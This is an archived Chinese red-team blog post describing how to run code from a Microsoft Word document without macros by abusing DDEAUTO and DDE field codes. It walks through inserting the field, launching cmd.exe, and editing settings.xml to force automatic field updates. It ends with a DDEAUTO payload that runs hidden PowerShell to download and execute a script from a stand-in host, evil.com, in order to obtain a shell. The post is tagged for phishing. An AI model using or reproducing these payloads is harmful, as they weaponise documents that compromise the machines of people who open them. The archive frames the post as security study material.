---
title: MSWord Code Exec Without Macro
author: Ridter
blog_name: Evi1cg's blog
blog_url: https://evi1cg.me/
source_url: https://evi1cg.me/archives/MSWord_Code_Exec_Without_Macro.html
published_at: '2017-10-11'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- office
- phishing
summary: 今天学到了一个新的Word执行代码的方式，也是不需要启用宏的，所以分享给大家一波。操作也挺简单的。首先新建一个word文档，然后插入域： 选择 = (Formula) 右键，切换域代码 代码处修改为：1{DDEAUTO c:\\windows\\system32\\cmd.exe
  "/k calc.exe" } 之后，...
license: 版权归原作者所有
content_hash: sha256:96417b98365ee5ada7dd9a5ff68e3b016c891c53952b6755fb2411c772d7d18a
---

> **原文标题**：MSWord Code Exec Without Macro
> **作者 / 博客**：Ridter（[Evi1cg's blog](https://evi1cg.me/)）
> **原文链接**：<https://evi1cg.me/archives/MSWord_Code_Exec_Without_Macro.html>
> **发布日期**：2017-10-11 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

今天学到了一个新的Word执行代码的方式，也是不需要启用宏的，所以分享给大家一波。操作也挺简单的。
首先新建一个word文档，然后插入域：

![1507690693509.png](./images/01.webp)

选择 **`= (Formula)`**

![1507690775534.png](./images/02.webp)

右键，切换域代码

![1507690814044.png](./images/03.webp)

代码处修改为：

```dockerfile
{DDEAUTO c:\\windows\\system32\\cmd.exe "/k calc.exe"  }
```

![1507690880290.png](./images/04.webp)

之后，右键更新域，再把文档改成**`docx`**格式即可。最终效果如下：

![2.gif](./images/05.gif)

比较鸡肋的是点是以后才会执行。

除了使用**`DDEAUTO`**，使用**`DDE`**也是可以的，具体如下：

```lsl
{DDE "c:\\windows\\system32\\cmd.exe" "/c notepad" }
```

需要注意的是，使用DDE不会自动执行，需要对文档进行修改，将文档重命名为rar，打开以后修改 ***`word/settings.xml`***,添加

```groovy
<w:updateFields w:val="true"/>
```

使用DDE效果如下：

![dde.gif](./images/06.gif)

个人感觉使用DDE效果更好点。

如何获取交互式shell ？

```dockerfile
{ DDEAUTO c:\\Windows\\System32\\cmd.exe "/k powershell.exe -NoP -sta -NonI -W Hidden $e=(New-Object System.Net.WebClient).DownloadString('http://evil.com/evil.ps1');powershell -e $e "}
```
